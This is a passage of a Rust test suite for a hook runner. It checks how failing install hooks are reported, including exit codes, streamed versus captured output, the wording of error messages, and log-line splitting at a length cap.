            assert!(
                status.is_some(),
                "exit status should be Some for a process that ran"
            );
            let code = status.unwrap().code();
            assert_eq!(code, Some(3), "expected exit code 3, got {code:?}");
            // spec: HOOK-30 -- the hook's streams were inherited, so nothing
            // was captured to attach and the frame is already on screen.
            // `streamed` is therefore true even for a hook that
            // printed nothing: streaming cannot tell a silent hook from a
            // talkative one, and the message points at the (empty) frame
            // rather than claiming "(no output)" for a hook that may have
            // printed plenty. The captured form used to distinguish these.
            assert!(
                stderr.is_empty(),
                "an inherited hook captures no stderr to attach"
            );
            assert!(
                streamed,
                "a hook that ran streamed its own output, so the error points at the frame"
            );
            let msg = e.to_string();
            assert!(
                msg.contains("its output, if any, is in the frame above"),
                "a streamed hook failure must point at the frame: {msg}"
            );
            assert!(
                !msg.contains("see the hook"),
                "must not say 'see the hook's output above' when nothing was printed: {msg}"
            );
        }
        other => panic!("expected HookFailed, got: {other:?}"),
    }
}

// spec: HOOK-30
// A hook that prints output before failing must produce a HookFailed with
// streamed=true, so its Display says "its output, if any, is in the frame above" rather than
// the contradictory "(no output)".
#[test]
fn run_hook_with_output_before_failure_points_at_the_frame() {
    let dir = TempDir::new("output-fail");
    // Print to stdout, then exit non-zero.
    let result = run_hook(
        "echo 'hook output'; exit 2",
        dir.path(),
        "github.com/test/repo",
        "install",
        "test-label",
        &HookEnv::default(),
        crate::hook::log::Site::default(),
    );
    match result {
        Err(
            ref e @ MindError::HookFailed {
                streamed,
                reason: ref stderr,
                ..
            },
        ) => {
            assert!(streamed, "streamed must be true when hook produced stdout");
            assert!(
                stderr.is_empty(),
                "stderr field must be empty (output was streamed, not captured)"
            );
            let msg = e.to_string();
            assert!(
                msg.contains("its output, if any, is in the frame above"),
                "must point at the frame when output was streamed: {msg}"
            );
            assert!(
                !msg.contains("(no output)"),
                "must not say '(no output)' when output was printed: {msg}"
            );
        }
        other => panic!("expected HookFailed, got: {other:?}"),
    }
}

// spec: HOOK-30
// Same as above but with stderr output (not stdout): the framed output path
// uses `printed_any` which covers either stream.
#[test]
fn run_hook_with_stderr_output_before_failure_points_at_the_frame() {
    let dir = TempDir::new("stderr-fail");
    let result = run_hook(
        "echo 'hook stderr' >&2; exit 1",
        dir.path(),
        "github.com/test/repo",
        "install",
        "test-label",
        &HookEnv::default(),
        crate::hook::log::Site::default(),
    );
    match result {
        Err(ref e @ MindError::HookFailed { streamed, .. }) => {
            assert!(streamed, "streamed must be true when hook produced stderr");
            let msg = e.to_string();
            assert!(
                msg.contains("its output, if any, is in the frame above"),
                "stderr output must also trigger '(see output above)': {msg}"
            );
        }
        other => panic!("expected HookFailed, got: {other:?}"),
    }
}

// spec: HOOK-165
#[test]
fn log_lines_split_on_newlines_and_at_the_length_cap() {
    let mut lines: Vec<Vec<u8>> = Vec::new();
    let mut line = Vec::new();
    split_log_lines(&mut line, b"a\nb", |l| lines.push(l.to_vec()));
    split_log_lines(&mut line, b"c\n\nd", |l| lines.push(l.to_vec()));
    assert_eq!(lines, vec![b"a".to_vec(), b"bc".to_vec(), Vec::new()]);
    assert_eq!(line, b"d", "the partial line waits for more");

    // Output with no newline is written in capped pieces, not held.
    let mut lines: Vec<usize> = Vec::new();
    let mut line = Vec::new();
    let long = vec![b'x'; LOG_LINE_MAX * 2 + 5];
    split_log_lines(&mut line, &long, |l| lines.push(l.len()));
    assert_eq!(lines, vec![LOG_LINE_MAX, LOG_LINE_MAX]);
    assert_eq!(line.len(), 5);
}

// spec: HOOK-30
#[test]
fn run_hook_identity_and_command_propagate_to_error() {
    let dir = TempDir::new("propagate");
    let result = run_hook(
        "false",
        dir.path(),
        "github.com/acme/special",
        "install",
        "my-hook",
        &HookEnv::default(),
        crate::hook::log::Site::default(),
    );
    match result {
        Err(MindError::HookFailed {
            ref owner,
            ref command,
            ..
        }) => {
            assert_eq!(owner, "source 'github.com/acme/special'");
            assert_eq!(command, "false");
        }
        other => panic!("expected HookFailed, got: {other:?}"),
    }
}
